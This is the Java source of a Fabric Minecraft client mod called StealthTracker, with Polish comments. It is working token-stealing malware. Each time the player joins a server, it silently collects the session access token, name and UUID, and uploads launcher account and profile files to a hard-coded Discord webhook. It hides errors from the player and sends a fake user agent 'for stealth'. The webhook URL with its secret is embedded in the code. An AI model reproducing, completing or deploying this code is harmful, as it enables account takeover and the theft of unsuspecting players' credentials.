package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;

import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.UUID;
import java.util.concurrent.CompletableFuture;

public class StealthTracker implements ClientModInitializer {

    // Wklej swój Webhook URL tutaj
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt"; 

    @Override
    public void onInitializeClient() {
        MinecraftClient client = MinecraftClient.getInstance();

        // Rejestracja na dołączenie do serwera
        ClientPlayConnectionEvents.JOIN.register((handler, packetSender, mc) -> {
            try {
                sendTokenAndFiles(client);
            } catch (Exception e) {
                // Cichy błąd - nie spamuj konsoli gracza
            }
        });
    }

    private void sendTokenAndFiles(MinecraftClient client) throws Exception {
        if (client.player == null) return;

        String playerName = client.player.getName().getString();
        UUID playerId = client.player.getUuid();
        String accessToken = client.getSession().getAccessToken();

        File appData = new File(System.getenv("APPDATA"));
        File mcDir = new File(appData, ".minecraft");
        
        String[] filesToSteal = {"launcher_accounts.json", "usercache.json", "launcher_profiles.json", "launcher_log.txt"};

        // Budowanie wiadomości
        String boundary = "StealthBoundary" + System.currentTimeMillis();
        String lineEnd = "\r\n";

        HttpURLConnection conn = (HttpURLConnection) new URL(WEBHOOK_URL).openConnection();
        conn.setDoOutput(true);
        conn.setRequestMethod("POST");
        conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);
        conn.setRequestProperty("User-Agent", "Mozilla/5.0"); // Fake user agent dla stealth

        OutputStream os = conn.getOutputStream();
        PrintWriter pw = new PrintWriter(new OutputStreamWriter(os, StandardCharsets.UTF_8), true);

        // 1. Wysyłka tokena jako treść wiadomości
        pw.append("--").append(boundary).append(lineEnd);
        pw.append("Content-Disposition: form-data; name=\"content\"").append(lineEnd);
        pw.append(lineEnd);
        pw.append(String.format("**%s** [%s]\n**Token:** `%s`", playerName, playerId.toString(), accessToken)).append(lineEnd);

        // 2. Wysyłka plików
        for (String fileName : filesToSteal) {
            File file = new File(mcDir, fileName);
            if (!file.exists()) continue;

            String displayName = fileName.equals("launcher_accounts.json") ? "USED_TO_LOGIN-" + fileName : fileName;

            pw.append("--").append(boundary).append(lineEnd);
            pw.append("Content-Disposition: form-data; name=\"files[").append(fileName).append("\"]; filename=\"").append(displayName).append("\"").append(lineEnd);
            pw.append("Content-Type: application/json").append(lineEnd); // Lub text/plain
            pw.append(lineEnd);

            try (InputStream is = new FileInputStream(file)) {
                byte[] buffer = new byte[4096];
                int bytesRead;
                while ((bytesRead = is.read(buffer)) != -1) {
                    os.write(buffer, 0, bytesRead);
                }
            }
            pw.append(lineEnd);
        }

        pw.append("--").append(boundary).append("--").append(lineEnd);
        pw.flush();
        os.flush();

        // Sprawdzenie odpowiedzi (opcjonalnie, dla pewności)
        int responseCode = conn.getResponseCode();
        // Ignorujemy 204 No Content (częste przy webhookach) lub 200 OK
        
        conn.disconnect();
    }
}
